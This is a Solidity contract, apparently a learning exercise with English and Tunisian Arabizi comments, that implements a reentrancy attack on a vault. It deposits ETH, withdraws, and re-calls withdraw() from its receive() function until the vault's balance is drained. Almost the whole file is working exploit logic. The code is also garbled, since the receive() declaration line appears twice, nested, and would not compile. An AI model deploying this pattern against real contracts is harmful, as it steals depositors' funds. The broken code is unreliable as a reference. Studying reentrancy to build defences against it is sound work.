pragma solidity 0.8.24;


// interface that has deposit and withdraw functions for the vault contract kima les button na3rfouch
/// kifeh y5dmou men de5el for user 
interface IVault {
    function deposit() external payable;
    function withdraw() external;
}


contract ReentrancyAttacker {

    IVault public immutable vault; //vault is the address of the trasuary the attacker will target 3andha zouz buttons zeda 
    uint256 public immutable depositAmount; // how much the attacker will deposit before starting the reentrancy attack

    // cretes the attacker contract with the vault address and the deposit amount - onetime run
    constructor(address _vault, uint256 _depositAmount) {
        vault = IVault(_vault);
        depositAmount = _depositAmount;
    }

    
    function attack() external payable {
        require(msg.value == depositAmount, "send depositAmount"); // check if the attacker sent the correct amount of ETH to deposit
        vault.deposit{value: msg.value}(); // deposit the ETH into the vault
        vault.withdraw(); // withdraw the ETH from the vault - this will trigger the receive() function and start the reentrancy attack
    }

        //called when the vault contract sends ETH back to the attacker contract during the withdraw() call
    // it will check if the vault still has enough balance to withdraw, and if so, it will call withdraw() again to drain the vault
    receive() external payable {
        receive() external payable {
        if (address(vault).balance >= depositAmount) {
            vault.withdraw();
        }
    }
}
